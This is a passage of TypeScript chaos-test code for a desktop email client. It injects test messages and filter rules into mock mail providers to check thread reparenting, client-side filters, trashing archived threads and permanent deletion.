      primaryFolder: "Projects/Wave30PrimaryFolder",
      copyFolder: "Projects/Wave30CopyLabel",
    },
    {
      accountId: "proton-1",
      primaryFolder: "Folders/Wave30PrimaryFolder",
      copyFolder: "Labels/Wave30CopyLabel",
    },
  ];

  interface StagedW30 {
    mb: MailboxSpec;
    primaryFolder: string;
    copyFolder: string;
    primaryRootSubject: string;
    primaryRootMsgId: string;
    primaryBridgeSubject: string;
    primaryBridgeMsgId: string;
    primaryChildSubject: string;
    primaryChildMsgId: string;
    copyRootSubject: string;
    copyRootMsgId: string;
    copyBridgeSubject: string;
    copyBridgeMsgId: string;
    copyChildSubject: string;
    copyChildMsgId: string;
    copyChildRaw: Buffer;
  }

  const staged: StagedW30[] = [];

  // Phase 1a: Create custom folders and deliver shallow leaf replies (referencing ONLY <bridge>,
  // NOT <root>) BEFORE <root> and <bridge> exist so JWZ assigns oldTid = hash(<bridge>):
  //   - Leaf A -> primaryFolder ONLY (primary imap_folder = primaryFolder)
  //   - Leaf B -> INBOX ONLY first (so primary imap_folder = INBOX)
  for (const target of targets) {
    const mb = manifest.mailboxes.find((m) => m.accountId === target.accountId);
    if (!mb) continue;
    const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
    const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;

    await safeAttack("wave30-reparent-labels", mb.accountId, `${mb.providerKind}-phase1a-deliver-children`, async () => {
      await runImapScript(host, port, mb.email, mb.secret, [
        `CREATE "${target.primaryFolder}"`,
        `CREATE "${target.copyFolder}"`,
      ]);

      const primaryRootSubject = `Wave30 PrimaryRoot ${tag} ${mb.providerKind}`;
      const primaryRootMsgId = `<wave30-primary-root-${mb.accountId}-${tag}@reparent.test>`;
      const primaryBridgeSubject = `Re: ${primaryRootSubject} [bridge]`;
      const primaryBridgeMsgId = `<wave30-primary-bridge-${mb.accountId}-${tag}@reparent.test>`;
      const primaryChildSubject = `Re: ${primaryRootSubject} [leaf]`;
      const primaryChildMsgId = `<wave30-primary-child-${mb.accountId}-${tag}@reparent.test>`;

      const copyRootSubject = `Wave30 CopyRoot ${tag} ${mb.providerKind}`;
      const copyRootMsgId = `<wave30-copy-root-${mb.accountId}-${tag}@reparent.test>`;
      const copyBridgeSubject = `Re: ${copyRootSubject} [bridge]`;
      const copyBridgeMsgId = `<wave30-copy-bridge-${mb.accountId}-${tag}@reparent.test>`;
      const copyChildSubject = `Re: ${copyRootSubject} [leaf]`;
      const copyChildMsgId = `<wave30-copy-child-${mb.accountId}-${tag}@reparent.test>`;

      const primaryChildRaw = buildMimeMessage({
        from: `Wave30 ChildA <wave30-child-a@reparent.test>`,
        to: [mb.email],
        subject: primaryChildSubject,
        date: new Date(now - 30_000),
        messageId: primaryChildMsgId,
        inReplyTo: primaryBridgeMsgId,
        references: [primaryBridgeMsgId],
        textBody: `Wave30 leaf reply stored in custom folder ${target.primaryFolder} before its bridge/root arrive.`,
      });

      const copyChildRaw = buildMimeMessage({
        from: `Wave30 ChildB <wave30-child-b@reparent.test>`,
        to: [mb.email],
        subject: copyChildSubject,
        date: new Date(now - 25_000),
        messageId: copyChildMsgId,
        inReplyTo: copyBridgeMsgId,
        references: [copyBridgeMsgId],
        textBody: `Wave30 leaf reply stored in INBOX with a secondary copy in ${target.copyFolder} before its bridge/root arrive.`,
      });

      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: target.primaryFolder,
        rawBase64: primaryChildRaw.toString("base64"),
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: copyChildRaw.toString("base64"),
      });

      staged.push({
        mb,
        primaryFolder: target.primaryFolder,
        copyFolder: target.copyFolder,
        primaryRootSubject,
        primaryRootMsgId,
        primaryBridgeSubject,
        primaryBridgeMsgId,
        primaryChildSubject,
        primaryChildMsgId,
        copyRootSubject,
        copyRootMsgId,
        copyBridgeSubject,
        copyBridgeMsgId,
        copyChildSubject,
        copyChildMsgId,
        copyChildRaw,
      });
      return `folders=2 children=2`;
    });
  }

  // Sync Phase 1a: store Leaf A in primaryFolder and Leaf B in INBOX (oldTid = hash(<bridge>))
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));

  // Phase 1b: Deliver secondary copy of Leaf B into copyFolder (so message_folder_copies + thread_labels get folder-<copyFolder>)
  for (const item of staged) {
    await safeAttack("wave30-reparent-labels", item.mb.accountId, `${item.mb.providerKind}-phase1b-deliver-copy`, async () => {
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: item.mb.providerKind,
        email: item.mb.email,
        mailbox: item.copyFolder,
        rawBase64: item.copyChildRaw.toString("base64"),
      });
      return `copyFolder=${item.copyFolder}`;
    });
  }

  // Sync Phase 1b: record Leaf B's secondary copy in message_folder_copies and merge folder-<copyFolder> onto oldTidB
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));

  // Phase 2: Deliver the late-arriving ROOT + BRIDGE messages into Sent, triggering reparentOps
  // (oldTid = hash(<bridge>) -> newTid = hash(<root>))!
  for (const item of staged) {
    await safeAttack("wave30-reparent-labels", item.mb.accountId, `${item.mb.providerKind}-phase2-deliver-late-roots`, async () => {
      const primaryRootRaw = buildMimeMessage({
        from: item.mb.email,
        to: [`wave30-child-a@reparent.test`],
        subject: item.primaryRootSubject,
        date: new Date(now - 180_000),
        messageId: item.primaryRootMsgId,
        textBody: `Wave30 late-arriving root in Sent for primary custom-folder child in ${item.primaryFolder}.`,
      });
      const primaryBridgeRaw = buildMimeMessage({
        from: item.mb.email,
        to: [`wave30-child-a@reparent.test`],
        subject: item.primaryBridgeSubject,
        date: new Date(now - 120_000),
        messageId: item.primaryBridgeMsgId,
        inReplyTo: item.primaryRootMsgId,
        references: [item.primaryRootMsgId],
        textBody: `Wave30 late-arriving bridge in Sent linking root to leaf in ${item.primaryFolder}.`,
      });
      const copyRootRaw = buildMimeMessage({
        from: item.mb.email,
        to: [`wave30-child-b@reparent.test`],
        subject: item.copyRootSubject,
        date: new Date(now - 175_000),
        messageId: item.copyRootMsgId,
        textBody: `Wave30 late-arriving root in Sent for INBOX+${item.copyFolder} child.`,
      });
      const copyBridgeRaw = buildMimeMessage({
        from: item.mb.email,
        to: [`wave30-child-b@reparent.test`],
        subject: item.copyBridgeSubject,
        date: new Date(now - 115_000),
        messageId: item.copyBridgeMsgId,
        inReplyTo: item.copyRootMsgId,
        references: [item.copyRootMsgId],
        textBody: `Wave30 late-arriving bridge in Sent linking root to INBOX+${item.copyFolder} leaf.`,
      });

      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: item.mb.providerKind,
        email: item.mb.email,
        mailbox: "Sent",
        rawBase64: primaryRootRaw.toString("base64"),
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: item.mb.providerKind,
        email: item.mb.email,
        mailbox: "Sent",
        rawBase64: primaryBridgeRaw.toString("base64"),
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: item.mb.providerKind,
        email: item.mb.email,
        mailbox: "Sent",
        rawBase64: copyRootRaw.toString("base64"),
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: item.mb.providerKind,
        email: item.mb.email,
        mailbox: "Sent",
        rawBase64: copyBridgeRaw.toString("base64"),
      });

      await adminFault(ep.adminUrl, "/fault/record-late-root-reparent-label", {
        accountId: item.mb.accountId,
        scenario: "primary-custom-folder-reparent",
        rootSubject: item.primaryRootSubject,
        childSubject: item.primaryChildSubject,
        customFolderPath: item.primaryFolder,
        expectedLabels: ["SENT", `folder-${item.primaryFolder}`],
      });
      await adminFault(ep.adminUrl, "/fault/record-late-root-reparent-label", {
        accountId: item.mb.accountId,
        scenario: "secondary-copy-label-reparent",
        rootSubject: item.copyRootSubject,
        childSubject: item.copyChildSubject,
        customFolderPath: item.copyFolder,
        expectedLabels: ["SENT", "INBOX", `folder-${item.copyFolder}`],
      });
      return `lateRoots=2 lateBridges=2`;
    });
  }

  // Sync Phase 2: let imapDeltaSync ingest the late roots and reparent both threads
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3000));
}

/**
 * Wave 31: Client-Side Mail Filter Execution Across All 5 Providers
 * (Gmail, Microsoft Graph, Exchange EWS, IMAP, Proton Bridge).
 *
 * Targets premature `isFiltered: true` thread upsert in `src/services/microsoft/graphSync.ts`
 * (lines 240 & 306, shared by both Microsoft Graph and Exchange EWS):
 * `storeGraphPage` calls `upsertThread({ ..., isFiltered: true })` and `recomputeThread(...)`
 * (which also passes `isFiltered: true`) BEFORE calling `addEmail(...)` at line 396.
 * `addEmail` -> `filterEmail` -> `isEmailFiltered` reads `threads.is_filtered = 1` and
 * short-circuits with `{ filtered: false }`, silently bypassing ALL client-side filter rules
 * on every newly synced Graph and EWS email.
 *
 * For one mailbox of each of the 5 provider kinds:
 * 1. Insert an enabled filter rule into `filter_rules` matching a unique subject token with
 *    actions `{ markRead: true, star: true }`.
 * 2. Deliver two brand-new unread, unstarred emails into INBOX: one matching the filter token
 *    and one non-matching control email.
 * 3. Trigger sync and assert via oracle that:
 *    - The matching email is marked read (`is_read = 1`) and starred (`is_starred = 1` + STARRED label).
 *    - The non-matching control email remains unread (`is_read = 0`) and unstarred (`is_starred = 0`).
 */
async function runWave31ClientSideFilterExecution(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const tag = Date.now();
  const seenProviders = new Set<MailboxSpec["providerKind"]>();
  const targets: MailboxSpec[] = [];
  for (const mb of manifest.mailboxes) {
    if (seenProviders.has(mb.providerKind)) continue;
    seenProviders.add(mb.providerKind);
    targets.push(mb);
  }

  for (const mb of targets) {
    await safeAttack("wave31-client-filter", mb.accountId, `${mb.providerKind}-install-and-deliver`, async () => {
      const filterId = `wave31-filter-${mb.accountId}-${tag}`;
      const matchToken = `WAVE31MATCH-${mb.accountId}-${tag}`;
      const matchSubject = `Wave31 Filter Target ${matchToken}`;
      const controlSubject = `Wave31 Control Unmatched ${mb.accountId}-${tag}`;

      const ins = await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/insert-filter-rule", {
        id: filterId,
        accountId: mb.accountId,
        name: `Wave 31 Auto-Triage (${mb.providerKind})`,
        criteria: { subject: matchToken },
        actions: { markRead: true, star: true },
      });
      if (!ins.ok) {
        throw new Error(`Failed to insert Wave 31 filter rule for ${mb.accountId}`);
      }

      const now = Date.now();
      const matchRaw = buildMimeMessage({
        from: `alerts@filter-sender.test`,
        to: [mb.email],
        subject: matchSubject,
        date: new Date(now - 5_000),
        messageId: `<wave31-match-${mb.accountId}-${tag}@filter-sender.test>`,
        textBody: `Wave 31 filter-matching incoming email for ${mb.accountId} (${mb.providerKind}).`,
      });
      const controlRaw = buildMimeMessage({
        from: `newsletter@other-sender.test`,
        to: [mb.email],
        subject: controlSubject,
        date: new Date(now - 2_000),
        messageId: `<wave31-ctrl-${mb.accountId}-${tag}@other-sender.test>`,
        textBody: `Wave 31 non-matching control email for ${mb.accountId} (${mb.providerKind}).`,
      });

      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: matchRaw.toString("base64"),
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: controlRaw.toString("base64"),
      });

      await adminFault(ep.adminUrl, "/fault/record-client-filter", {
        accountId: mb.accountId,
        filterId,
        matchSubject,
        controlSubject,
        expectMarkRead: true,
        expectStar: true,
      });

      return `filterId=${filterId} matchSubject=${matchSubject}`;
    });
  }

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3000));
}

/**
 * Wave 32: Client-Side Filter Routing Actions (`trash` and `applyLabel + archive`)
 * Across All 5 Providers (Gmail, Microsoft Graph, Exchange EWS, IMAP, Proton Bridge).
 *
 * Targets a fatal ordering & fallback collision between:
 *   1. `src/services/filters/filterEngine.ts` (`computeFilterActions` lines 69–96 and
 *      `applyFiltersToMessages` lines 158–163):
 *      - `{ trash: true }` emits `addLabelIds: ["TRASH"], removeLabelIds: ["INBOX"]`.
 *      - `{ applyLabel: customLabelId, archive: true }` emits `addLabelIds: [customLabelId], removeLabelIds: ["INBOX"]`.
 *      - `applyFiltersToMessages` runs all `addThreadLabel` calls FIRST, then `removeThreadLabel(..., "INBOX")`.
 *   2. `src/services/email/msgraphProvider.ts` (lines 58–59, 188–191, 249–274) and
 *      `src/services/email/ewsProvider.ts` (lines 54–55, 188–191, 257–290):
 *      - `addLabel(threadId, "TRASH")` / `addLabel(threadId, customFolderId)` moves the message out of INBOX
 *        into `deleteditems` / `customFolderId` and relinks `messages.imap_folder`.
 *      - Immediately after, `removeLabel(threadId, "INBOX")` calls `this.archive(threadId, [])` ->
 *        `this.messageIds(threadId, [], "INBOX")`. Because the message is no longer in INBOX, `inFolder` is empty,
 *        and the fallback `(inFolder.length > 0 ? inFolder : chosen)` returns the already-moved message and
 *        moves it OUT of Trash / the custom folder and INTO `archive`!
 *
 * For one mailbox of each of the 5 provider kinds:
 * 1. Create a custom folder/label `Wave32Dest_<accountId>` on the server and sync it into SQLite.
 * 2. Insert two enabled filter rules:
 *    - Rule A: `{ trash: true }`
 *    - Rule B: `{ applyLabel: customLabelId, archive: true }`
 * 3. Deliver two brand-new unread emails into INBOX matching Rule A and Rule B.
 * 4. Trigger two syncs (ingest + filter execution, then server-state reconciliation) and assert via oracle that:
 *    - Rule A's email ends up in `TRASH` (not `INBOX`, not `archive`).
 *    - Rule B's email ends up in `customLabelId` (not `INBOX`, not `archive`).
 */
async function runWave32ClientSideFilterRouting(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const tag = Date.now();
  const seenProviders = new Set<MailboxSpec["providerKind"]>();
  const targets: MailboxSpec[] = [];
  for (const mb of manifest.mailboxes) {
    if (seenProviders.has(mb.providerKind)) continue;
    seenProviders.add(mb.providerKind);
    targets.push(mb);
  }

  const destLabelIds = new Map<string, string>();

  // Step 1: Create custom destination folder/label on each provider's server
  for (const mb of targets) {
    await safeAttack("wave32-client-filter-routing", mb.accountId, `${mb.providerKind}-create-dest-folder`, async () => {
      const folderName = `Wave32Dest_${mb.accountId}`;
      if (mb.providerKind === "gmail") {
        const res = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/labels`, {
          method: "POST",
          headers: { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" },
          body: JSON.stringify({ name: folderName }),
        });
        if (!res.ok) throw new Error(`Gmail create label failed: ${res.status}`);
        const created = (await res.json()) as { id: string };
        destLabelIds.set(mb.accountId, created.id);
        return `gmailLabelId=${created.id}`;
      }
      if (mb.providerKind === "msgraph") {
        const res = await fetch(`${ep.graphUrl}/v1.0/me/mailFolders`, {
          method: "POST",
          headers: { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" },
          body: JSON.stringify({ displayName: folderName }),
        });
        if (!res.ok) throw new Error(`Graph create folder failed: ${res.status}`);
        const created = (await res.json()) as { id: string };
        destLabelIds.set(mb.accountId, created.id);
        return `graphFolderId=${created.id}`;
      }
      if (mb.providerKind === "ews") {
        const soap =
          `<?xml version="1.0" encoding="utf-8"?>` +
          `<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages" xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types">` +
          `<s:Body><m:CreateFolder>` +
          `<m:ParentFolderId><t:DistinguishedFolderId Id="msgfolderroot"/></m:ParentFolderId>` +
          `<m:Folders><t:Folder><t:DisplayName>${folderName}</t:DisplayName></t:Folder></m:Folders>` +
          `</m:CreateFolder></s:Body></s:Envelope>`;
        const res = await fetch(ep.ewsUrl, {
          method: "POST",
          headers: { Authorization: `Bearer ${mb.secret}`, "Content-Type": "text/xml; charset=utf-8" },
          body: soap,
        });
        const xml = await res.text();
        const match = xml.match(/<t:FolderId\s+Id="([^"]+)"/);
        if (!res.ok || !match?.[1]) {
          throw new Error(`EWS CreateFolder failed (${res.status}): ${xml.slice(0, 200)}`);
        }
        destLabelIds.set(mb.accountId, match[1]);
        return `ewsFolderId=${match[1]}`;
      }
      // IMAP or Proton
      const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
      const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;
      await runImapScript(host, port, mb.email, mb.secret, [`CREATE "${folderName}"`]);
      const imapLabelId = `folder-${folderName}`;
      destLabelIds.set(mb.accountId, imapLabelId);
      return `imapLabelId=${imapLabelId}`;
    });
  }

  // Sync once so SuiteMail's labels table knows about the newly created destination folders/labels
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3000));

  // Step 2: Insert `trash` and `applyLabel + archive` filter rules and deliver matching INBOX emails
  for (const mb of targets) {
    const customLabelId = destLabelIds.get(mb.accountId);
    if (!customLabelId) continue;

    await safeAttack("wave32-client-filter-routing", mb.accountId, `${mb.providerKind}-install-and-deliver`, async () => {
      const trashFilterId = `wave32-trash-${mb.accountId}-${tag}`;
      const trashToken = `WAVE32TRASH-${mb.accountId}-${tag}`;
      const trashSubject = `Wave32 Auto-Trash Target ${trashToken}`;

      const routeFilterId = `wave32-route-${mb.accountId}-${tag}`;
      const routeToken = `WAVE32ROUTE-${mb.accountId}-${tag}`;
      const routeSubject = `Wave32 Auto-Route Target ${routeToken}`;

      const insTrash = await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/insert-filter-rule", {
        id: trashFilterId,
        accountId: mb.accountId,
        name: `Wave 32 Auto-Trash (${mb.providerKind})`,
        criteria: { subject: trashToken },
        actions: { trash: true },
      });
      if (!insTrash.ok) throw new Error(`Failed to insert Wave 32 trash filter for ${mb.accountId}`);

      const insRoute = await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/insert-filter-rule", {
        id: routeFilterId,
        accountId: mb.accountId,
        name: `Wave 32 ApplyLabel+Archive (${mb.providerKind})`,
        criteria: { subject: routeToken },
        actions: { applyLabel: customLabelId, archive: true },
      });
      if (!insRoute.ok) throw new Error(`Failed to insert Wave 32 route filter for ${mb.accountId}`);

      const now = Date.now();
      const trashRaw = buildMimeMessage({
        from: `spam-bot@wave32-filter.test`,
        to: [mb.email],
        subject: trashSubject,
        date: new Date(now - 4_000),
        messageId: `<wave32-trash-${mb.accountId}-${tag}@wave32-filter.test>`,
        textBody: `Wave 32 auto-trash filter target for ${mb.accountId} (${mb.providerKind}).`,
      });
      const routeRaw = buildMimeMessage({
        from: `billing@wave32-filter.test`,
        to: [mb.email],
        subject: routeSubject,
        date: new Date(now - 2_000),
        messageId: `<wave32-route-${mb.accountId}-${tag}@wave32-filter.test>`,
        textBody: `Wave 32 applyLabel+archive filter target for ${mb.accountId} (${mb.providerKind}).`,
      });

      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: trashRaw.toString("base64"),
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: routeRaw.toString("base64"),
      });

      await adminFault(ep.adminUrl, "/fault/record-client-filter-routing", {
        accountId: mb.accountId,
        scenario: "trash",
        filterId: trashFilterId,
        subject: trashSubject,
        expectedLabelId: "TRASH",
        forbiddenLabelIds: ["INBOX", "archive"],
      });
      await adminFault(ep.adminUrl, "/fault/record-client-filter-routing", {
        accountId: mb.accountId,
        scenario: "apply-label-and-archive",
        filterId: routeFilterId,
        subject: routeSubject,
        expectedLabelId: customLabelId,
        forbiddenLabelIds: ["INBOX", "archive"],
      });

      return `trashFilter=${trashFilterId} routeFilter=${routeFilterId} destLabel=${customLabelId}`;
    });
  }

  // Sync 1 ingests & runs client filters; Sync 2 reconciles server-side folder truth back into SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3000));
}

/**
 * Wave 33: Client-Side UI Trash Action on Archived / Non-INBOX Threads Across All 5 Providers.
 *
 * Targets a real regression in `MsGraphProvider.trash()` (`src/services/email/msgraphProvider.ts:196-199`)
 * and `EwsProvider.trash()` (`src/services/email/ewsProvider.ts:196-199`):
 *   - Both call `this.messageIds(threadId, messageIds, "INBOX")`.
 *   - In `messageIds()` (`msgraphProvider.ts:58-62`, `ewsProvider.ts:54-58`), if no message in the
 *     thread lives in `INBOX` and every message has a known `imap_folder` (e.g. `archive` or a custom
 *     folder), `messageIds()` returns `[]`!
 *   - `this.moveAll([], "deleteditems")` then silently succeeds as a NO-OP without issuing ANY remote
 *     Move request, while `emailActions.ts` optimistically marks `TRASH` in local SQLite `thread_labels`.
 *   - Result: Trashing any archived or custom-folder thread on Graph/EWS is silently dropped on the
 *     server, causing permanent client/server divergence (message remains in Archive on the server).
 *
 * For one mailbox of each of the 5 provider kinds:
 * 1. Inject a fresh message directly into `Archive` (NOT `INBOX`).
 * 2. Trigger a sync so SuiteMail ingests it into SQLite (`imap_folder = archive` / archived All Mail).
 * 3. Via Playwright CDP on the real Electron UI, switch to the account, search for the archived
 *    message, open it, and click the real `Delete` (Trash) button in `ActionBar.tsx`.
 * 4. Restore the default account in the UI (`gmail-1`) and trigger reconciliation syncs.
 * 5. Assert via oracle that the message is actually in Trash on the server (Gmail/Graph/EWS) AND
 *    converged to `TRASH` (and not `archive` on Graph/EWS) in SQLite.
 */
async function runWave33NonInboxTrash(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const tag = Date.now();
  const seenProviders = new Set<MailboxSpec["providerKind"]>();
  const targets: MailboxSpec[] = [];
  for (const mb of manifest.mailboxes) {
    if (seenProviders.has(mb.providerKind)) continue;
    seenProviders.add(mb.providerKind);
    targets.push(mb);
  }

  const injectedSubjects = new Map<string, string>();

  // Step 1: Inject an archived (non-INBOX) message into each provider
  for (const mb of targets) {
    await safeAttack("wave33-non-inbox-trash", mb.accountId, `${mb.providerKind}-inject-archived`, async () => {
      const subject = `Wave33ArchiveTrash-${mb.accountId}-${tag}`;
      const raw = buildMimeMessage({
        from: `archive-sender@wave33.test`,
        to: [mb.email],
        subject,
        date: new Date(Date.now() - 2_000),
        messageId: `<wave33-arch-${mb.accountId}-${tag}@wave33.test>`,
        textBody: `Wave 33 archived non-INBOX trash target for ${mb.accountId} (${mb.providerKind}).`,
      });
      await adminFault(ep.adminUrl, "/fault/inject-archive-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        rawBase64: raw.toString("base64"),
      });
      injectedSubjects.set(mb.accountId, subject);
      return `subject=${subject}`;
    });
  }

  // Sync so all 5 archived messages are ingested into SQLite + FTS5
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));

  // Step 2: Open each archived message in the real SuiteMail UI and click the Delete (Trash) button
  for (const mb of targets) {
    const subject = injectedSubjects.get(mb.accountId);
    if (!subject) continue;

    await safeAttack("wave33-non-inbox-trash", mb.accountId, `${mb.providerKind}-ui-trash-archived`, async () => {
      const res = await adminFaultJson<{ ok: boolean; error?: string }>(ep.adminUrl, "/fault/ui-trash-thread", {
        accountId: mb.accountId,
        email: mb.email,
        subject,
      });
      if (!res.ok) {
        throw new Error(`UI trash failed for ${mb.accountId}: ${res.error ?? "unknown error"}`);
      }
      await adminFault(ep.adminUrl, "/fault/record-non-inbox-trash", {
        accountId: mb.accountId,
        subject,
        sourceFolder: "archive",
      });
      return `trashedViaUi=${subject}`;
    });
  }

  // Restore default active account (gmail-1) so post-convergence live UI checks (Waves 21 & 24) start cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  // Trigger reconciliation syncs so server truth flows back into SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));
}

/**
 * Wave 34: Client-Side UI Permanent Delete ("Delete permanently" in Trash) Across IMAP, Proton, MSGraph, and EWS.
 *
 * Targets a critical 4-provider bug in `executeEmailAction` (`src/services/emailActions.ts:229-234, 404-430`)
 * combined with `ImapSmtpProvider.permanentDelete` (`src/services/email/imapSmtpProvider.ts:319-329`),
 * `MsGraphProvider.permanentDelete` (`src/services/email/msgraphProvider.ts:201-210`), and
 * `EwsProvider.permanentDelete` (`src/services/email/ewsProvider.ts:201-210`):
 *   1. Every UI caller (`ActionBar.tsx:162`, `EmailList.tsx:268,283`, `ContextMenuPortal.tsx:347`,
 *      `useKeyboardShortcuts.ts:369,385`, `useThreadSwipe.tsx:161`) invokes
 *      `permanentDeleteThread(accountId, threadId, [])` with an empty `messageIds` array.
 *   2. `executeEmailAction` runs `applyLocalDbUpdate` BEFORE `executeViaProvider`, executing
 *      `DELETE FROM threads WHERE account_id = $1 AND id = $2`. Because `messages` has
 *      `FOREIGN KEY (account_id, thread_id) REFERENCES threads(account_id, id) ON DELETE CASCADE`,
 *      SQLite immediately deletes all `messages` rows for the thread BEFORE the provider runs.
 *   3. When `executeViaProvider` then calls `provider.permanentDelete(threadId, [])`:
 *      - `MsGraphProvider` & `EwsProvider` call `this.messageIds(threadId, [])` -> `getMessagesForThread()`
 *        returns `[]` (already cascade-deleted!) -> silent NO-OP without ever calling DELETE on the server!
 *      - `ImapSmtpProvider` ignores `_threadId` altogether and calls `this.groupByFolder([])` -> empty Map
 *        -> silent NO-OP without ever issuing IMAP EXPUNGE!
 *   4. Result: "Delete permanently" / "Empty Trash" shows a "Permanently deleted" toast and wipes the
 *      thread locally, while leaving the message permanently intact on the server across all 4 providers.
 *
 * For one mailbox of each of the 4 providers that support permanent delete (`imap`, `proton`, `ews`, `msgraph`):
 * 1. Inject a fresh message directly into `Trash` (`deleteditems` on Graph/EWS, `Trash` on IMAP/Proton).
 * 2. Sync so SuiteMail ingests it into SQLite Trash.
 * 3. Via Playwright CDP on the real Electron UI, switch to the account, open the Trash view, open the
 *    thread, and click the real `Delete permanently` button in `ActionBar.tsx`.
 * 4. Restore the default account in the UI (`gmail-1`) and trigger a reconciliation sync.
 * 5. Assert via oracle that the message is actually deleted on the server AND does not resurrect in SQLite.
 */
async function runWave34PermanentDeleteFromTrash(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const tag = Date.now();
  const supportedProviders = new Set<MailboxSpec["providerKind"]>(["imap", "proton", "ews", "msgraph"]);
  const seenProviders = new Set<MailboxSpec["providerKind"]>();
  const targets: MailboxSpec[] = [];
  for (const mb of manifest.mailboxes) {
    if (!supportedProviders.has(mb.providerKind) || seenProviders.has(mb.providerKind)) continue;
    seenProviders.add(mb.providerKind);
    targets.push(mb);
  }

  const injectedSubjects = new Map<string, string>();

  // Step 1: Inject a message directly into Trash on each of the 4 providers
  for (const mb of targets) {
    await safeAttack("wave34-permanent-delete", mb.accountId, `${mb.providerKind}-inject-trash`, async () => {
      const subject = `Wave34PermDelete-${mb.accountId}-${tag}`;
      const raw = buildMimeMessage({
        from: `trash-sender@wave34.test`,
        to: [mb.email],
        subject,
        date: new Date(Date.now() - 2_000),
        messageId: `<wave34-trash-${mb.accountId}-${tag}@wave34.test>`,
        textBody: `Wave 34 permanent delete target in Trash for ${mb.accountId} (${mb.providerKind}).`,
      });
      await adminFault(ep.adminUrl, "/fault/inject-trash-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        rawBase64: raw.toString("base64"),
      });
      injectedSubjects.set(mb.accountId, subject);
      return `subject=${subject}`;
    });
  }

  // Sync so all 4 trashed messages are ingested into SQLite Trash
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));

  // Step 2: Open each trashed message in the real SuiteMail UI Trash view and click "Delete permanently"
  for (const mb of targets) {
    const subject = injectedSubjects.get(mb.accountId);
    if (!subject) continue;

    await safeAttack("wave34-permanent-delete", mb.accountId, `${mb.providerKind}-ui-delete-permanently`, async () => {
      const res = await adminFaultJson<{ ok: boolean; error?: string }>(ep.adminUrl, "/fault/ui-permanent-delete-trash", {
        accountId: mb.accountId,
        email: mb.email,
        subject,
      });
      if (!res.ok) {
        throw new Error(`UI permanent delete failed for ${mb.accountId}: ${res.error ?? "unknown error"}`);
      }
      await adminFault(ep.adminUrl, "/fault/record-permanent-delete", {
        accountId: mb.accountId,
        subject,
      });
      return `permanentlyDeletedViaUi=${subject}`;
    });
  }

  // Restore default active account (gmail-1) so post-convergence live UI checks (Waves 21 & 24) start cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  // Trigger reconciliation sync so any surviving server message or state divergence is caught
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));
}

async function runWave35UiComposeAndSend(manifest: ChaosManifest): Promise<void> {
  // Wave 35: Client-side UI Compose & Send lifecycle across all 5 providers.
